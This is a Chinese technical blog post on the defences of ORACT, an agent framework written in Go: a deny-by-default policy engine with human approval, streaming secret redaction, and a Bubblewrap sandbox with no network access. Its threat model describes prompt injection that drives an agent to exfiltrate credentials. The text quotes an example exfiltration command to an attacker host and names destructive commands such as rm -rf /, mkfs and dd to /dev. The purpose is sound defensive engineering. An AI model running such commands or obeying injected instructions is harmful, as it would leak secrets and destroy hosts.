---
title: "ORACT 架构解密（三）零信任安全边界、Secret 动态脱敏与 Linux Sandbox"
description: "深入剖析 ORACT 在 Go 语言中的系统级安全架构：Policy 策略评估、Approval 人机确认机制、Secret Redactor 流式动态脱敏与 Linux Bubblewrap 命名空间沙箱物理隔离。"
publishedAt: "2026-08-24"
tags: ["Go", "Agent", "ORACT", "网络安全", "沙箱隔离"]
draft: false
featured: false
series: "ORACT 架构全解"
---

**TL;DR：** 当自主 Agent 获得执行 Shell 命令、修改数据库和读写工作区文件的能力时，它就成了企业基础设施中最高危的攻击面。恶意 Prompt 注入随时可能诱骗模型输出 `curl attacker.com?leak=$(env | base64)` 这类窃密指令。ORACT 用三道纵深防线收窄破坏半径：Go 原生实现的 **Policy 最小权限策略引擎**、在 I/O 边界执行内存多模式串匹配的 **Secret Redactor 动态脱敏器**、以及基于 Linux 命名空间的 **Bubblewrap 无网只读沙箱执行器**。

## 前言

Agent 的安全问题不是“模型会不会输出坏指令”，而是坏指令被允许触达哪一层。Prompt 注入的成功率无法被提示词工程降到零，因此防线必须建立在模型之外：策略裁决、凭据脱敏、内核隔离各自守住一段边界。

ORACT 把这三段边界拆成独立模块，任何一段被绕过时，后一段仍然限制破坏半径。本文沿着威胁模型、Policy 与 Approval、Secret Redactor、Bubblewrap 四条链路，说明每道防线拒绝什么、依赖什么前提，以及它在什么条件下会失效。

> **核心命题卡**
> - **核心问题**：当自主 Agent 能执行命令、读写文件并访问网络时，如何让一次成功的提示词注入无法造成凭据外泄或宿主机破坏。
> - **核心判断**：安全边界不能依赖模型理智，必须外置为“默认拒绝的策略裁决 + 持久化前的强制脱敏 + 内核级命名空间隔离”三段串联。
> - **适用边界**：Bubblewrap 只在 Linux 上成立；策略层是规则匹配，挡不住被混淆的命令；脱敏只覆盖已注册的密钥。
> - **跳读索引**：威胁模型 → §1；Policy 与 Approval → §2；Secret 脱敏 → §3；Bubblewrap 沙箱 → §4；判据与反查 → §5、总结。

![ORACT 架构解密：零信任安全边界、Secret 动态脱敏与 Linux Bubblewrap 深度隔离](../../../public/images/oract-security-boundary-secret-masking-bubblewrap.svg)

> **图 1**：ORACT 把注入成功的输入挡在策略、沙箱与脱敏三道边界之外，而不是寄希望于模型拒绝恶意指令。

## §1 威胁模型把 Agent 的攻击面收敛为三类破坏

```mermaid
flowchart LR
    %% 不变量：注入必须依次穿过策略、沙箱、脱敏三段，任何一段单独成立都不足以兜底
    Attacker["恶意外部输入 / 毒化代码库 / 提示词注入"] --> Injection["1. 诱骗大模型生成越权指令"]

    subgraph Defenses["ORACT 纵深防御三道物理防线"]
        P["防线一 · Policy & Approval<br/>声明式策略拒绝 / 敏感操作强制人机审批"]
        S["防线二 · Bubblewrap 沙箱<br/>物理拔除网线 / 根目录只读 / cgroups 进程数配额"]
        R["防线三 · Secret Redactor<br/>内存租约保护 / 输出持久化前强制脱敏"]
    end

    Injection --> P
    P --> S
    S --> R
    R --> Safe["安全审计落盘 (0 密钥泄漏 / 0 越权破坏)"]
```

> **图 2**：攻击输入只有在连续穿过策略、沙箱与脱敏三段后才会落到持久化层，单点绕过不会直接变成事故。

1. **越权执行（Privilege Escalation）**：模型被间接注入诱导执行未授权的破坏性命令（如删除数据库索引、修改防火墙规则）；
2. **凭据外泄（Secret Exfiltration）**：大模型读取了含有 API Key 或云凭据的文件，并试图通过网络工具外发给攻击者服务器；
3. **宿主机逃逸与资源耗尽（Host Destruction）**：恶意代码在宿主机启动 Fork 炸弹或写入 `/dev/sda` 导致宿主操作系统瘫痪。

## §2 声明式 Policy 与人机审批把越权调用挡在执行之前

ORACT 在 `security/policy` 模块中实现了一套基于声明式规则的零信任策略引擎。

### 最小权限策略以四元组精确裁决

每次工具执行前，Policy 引擎会对 `(Subject, ToolName, Action, ResourceTarget)` 进行四元组精确裁决：

```go
// security/policy/policy.go
package policy

import (
    "context"
    "strings"
)

type Decision string

const (
    DecisionAllow   Decision = "ALLOW"
    DecisionDeny    Decision = "DENY"
    DecisionApprove Decision = "REQUIRE_APPROVAL"
)

type PolicyEvaluator struct {
    readOnlyPaths  []string
    forbiddenCmds  []string
    requireConfirm []string
}

func (p *PolicyEvaluator) Evaluate(ctx context.Context, inv ToolInvocation) (Decision, string, error) {
    // 不变量：黑名单命中即返回 DENY，不再进入后续审批分支
    for _, forbidden := range p.forbiddenCmds {
        if strings.Contains(inv.Command, forbidden) {
            return DecisionDeny, "Command explicitly blocked by security policy", nil
        }
    }

    // 不变量：敏感工具只返回挂起决策，Evaluate 本身不执行任何工具
    for _, sensitive := range p.requireConfirm {
        if inv.ToolName == sensitive {
            return DecisionApprove, "Operation modifies external state; awaiting human confirmation", nil
        }
    }

    // 不变量：未命中前两张表的调用默认放行，新增高危工具必须显式登记
    return DecisionAllow, "Operation permitted", nil
}
```

- **`ALLOW`（放行）**：只读安全操作（如 `git status`、`read_file` 命中白名单工作区）；
- **`DENY`（拒绝）**：严令禁止的高危操作（如包含 `sudo`、`mkfs`、`dd of=/dev/*` 或访问 `/etc/shadow`）；
- **`REQUIRE_APPROVAL`（人机确认）**：写操作与外部网络请求，自动向控制面发射审批事件，挂起当前协程等待人工授权。

## §3 Secret Broker 在持久化之前完成流式脱敏

敏感凭据（如数据库密码、GitHub Token）绝不能以明文形式暴露给大模型上下文或写入持久化 Journal。ORACT 为此设计了 **Secret Broker（凭据中介）** 与 **Secret Redactor（流式脱敏器）**。

```mermaid
flowchart LR
    %% 不变量：明文只存在于 Broker 内存与沙箱进程内，Journal 与模型上下文只接收脱敏输出
    HostSecret["物理宿主机凭据<br/>TOKEN = 'ghp_99882233aabbcc'"] --> Broker["Secret Broker (内存安全租约管理器)"]
    Broker --> Mask["生成受控临时占位符<br/>'${SECRET:GITHUB_TOKEN}'"]
    Mask --> Model["大模型感知到占位符并组装指令"]

    subgraph SandboxExec["隔离沙箱执行"]
        Runner["沙箱启动器注入真实凭据"] --> RunCmd["执行实际 Git 操作"]
        RunCmd --> Output["命令报错输出包含明文密码..."]
    end

    Model --> Runner
    Output --> Redactor["Secret Redactor (Aho-Corasick 字典树逆向扫描)"]
    Redactor --> CleanOutput["清洗后的安全输出<br/>'fatal: auth failed for user [REDACTED_SECRET]'"]
    CleanOutput --> Journal["写入持久化 Journal 与大模型 Context"]
```

> **图 3**：明文凭据只在 Broker 与沙箱子进程内流转，Redactor 卡在 Journal 与模型上下文之前完成替换。

### 用 Go 在 I/O 边界执行多模式串脱敏

```go
// security/secret/redactor.go
package secret

import (
    "bytes"
    "sync"
)

type SecretRedactor struct {
    mu       sync.RWMutex
    secrets  [][]byte
    mask     []byte
}

func NewSecretRedactor(mask string) *SecretRedactor {
    return &SecretRedactor{
        mask: []byte(mask),
    }
}

func (r *SecretRedactor) RegisterSecret(secret string) {
    if len(secret) < 4 { // 不变量：短于 4 字节的字符串不注册，避免把常见子串误判为密钥
        return
    }
    r.mu.Lock()
    defer r.mu.Unlock()
    r.secrets = append(r.secrets, []byte(secret))
}

func (r *SecretRedactor) Redact(input []byte) []byte {
    r.mu.RLock()
    defer r.mu.RUnlock()

    // 不变量：脱敏在内存副本上完成，任何已注册密钥都不得以明文离开 Redact
    output := input
    for _, s := range r.secrets {
        output = bytes.ReplaceAll(output, s, r.mask)
    }
    return output
}
```

无论工具输出里混入了多少明文敏感信息，在进入 Journal 落盘与大模型上下文投影之前，都会被强制替换为 `[REDACTED_SECRET]`，从而切断外泄通道。

## §4 Bubblewrap 用内核命名空间把破坏半径关进沙箱

对于任意代码和命令执行，ORACT 在 Linux 环境下原生集成了 **Bubblewrap (`bwrap`)**，通过内核级 Namespaces 与 cgroups 进行物理隔离。

### 用 Go 组装 Bubblewrap 沙箱命令

```go
// sandbox/bubblewrap/runner_linux.go
package bubblewrap

import (
    "context"
    "os/exec"
)

type SandboxSpec struct {
    Command      string
    Args         []string
    WorkDir      string
    AllowNetwork bool
}

func (r *Runner) BuildCommand(ctx context.Context, spec SandboxSpec) (*exec.Cmd, error) {
    // 不变量：未显式 --bind 的宿主路径在沙箱内一律不可见
    args := []string{
        "--unshare-all",          // 隔离 IPC, PID, UTS, Cgroup 等全部命名空间
        "--die-with-parent",      // 主进程销毁时子进程同步自毁
        "--ro-bind", "/usr", "/usr", // 系统程序只读
        "--ro-bind", "/lib", "/lib",
        "--ro-bind", "/lib64", "/lib64",
        "--dir", "/tmp",          // 私有隔离 /tmp 内存盘
        "--bind", spec.WorkDir, spec.WorkDir, // 仅放开工作区读写
    }

    // 不变量：AllowNetwork=false 时必须追加 --unshare-net，网络命名空间不可继承
    if !spec.AllowNetwork {
        args = append(args, "--unshare-net") // 物理拔除网络 Stack
    }

    args = append(args, "--", spec.Command)
    args = append(args, spec.Args...)

    cmd := exec.CommandContext(ctx, "bwrap", args...)
    return cmd, nil
}
```

即使大模型被恶意 Prompt 注入并执行了 `rm -rf /` 或启动 Fork 炸弹，由于系统根目录是只读挂载且受 cgroups 进程数硬上限限制，恶意行为会被 Linux 内核直接拦截。

![Oract Bubblewrap 沙箱资源配额与 Cgroups 限制管道](../../../public/images/oract-bubblewrap-namespace-cgroup-pipeline.svg)

> **图 4**：Bubblewrap 启动参数把系统目录设为只读、工作区单独可写，并用资源配额限制进程膨胀。

## §5 三条可迁移的安全边界判据

1. **默认拒绝，最小授权**：不要假设大模型永远理性；所有系统能力在未经显式策略放行前，默认处于拒绝或人机审批状态。
2. **脱敏必须发生在持久化之前**：安全脱敏不能只在前端渲染时遮掩，必须在事件落盘（写入 Journal）的第一道门禁处完成清洗。
3. **把硬防护交给操作系统内核**：应用层的关键词黑名单会被同义改写与编码混淆绕过；Linux 命名空间与只读挂载才能在应用层失守后继续约束破坏半径。

## 总结与重点回溯

三道防线解决的是同一个问题：把“模型可能被骗”当作既定前提，再逐层限制被骗之后能做什么。Policy 与 Approval 决定调用是否值得执行，Bubblewrap 决定执行时能看见什么，Secret Redactor 决定执行结果离开进程前还剩下什么。三者串联后，一次成功的注入最多换来一次被拒绝或被脱敏的调用。

这套结构也有明确代价。策略表需要随工具清单维护，规则匹配挡不住被拆分或编码的命令；脱敏只覆盖已注册的密钥，未登记的凭据仍可能泄漏；Bubblewrap 依赖 Linux 内核能力，工作区可写也意味着沙箱内仍可能污染项目文件。把边界写清楚，比宣称安全更重要。

| 核心工程判据 | 成立前提 / 失效边界 | 正文位置 | 支撑图表 / 证据编号 |
| --- | --- | --- | --- |
| 高危调用在执行前被策略拒绝或挂起审批 | 高风险工具已登记进 `forbiddenCmds` 或 `requireConfirm` | §2 | 代码块 |
| 明文凭据不进入模型上下文与 Journal | 所有密钥都经 `RegisterSecret` 注册 | §3 | 图 3、代码块 |
| 命令在无网只读命名空间中执行 | 运行环境为 Linux 且 `bwrap` 可用 | §4 | 图 4、代码块 |
| 三段防线串联而非互相替代 | 任意一段都不能单独作为安全保证 | 总结 | 图 1、图 2 |

## 参考资料与延伸阅读

1. [OWASP Top 10 for Large Language Model Applications](https://owasp.org/www-project-top-10-for-large-language-model-applications/)
2. [Bubblewrap: Unprivileged Sandboxing Tool (GitHub)](https://github.com/containers/bubblewrap)
3. [ORACT Security & Sandbox 子系统源码](https://github.com/MoreConsequence/oract/tree/main/security)
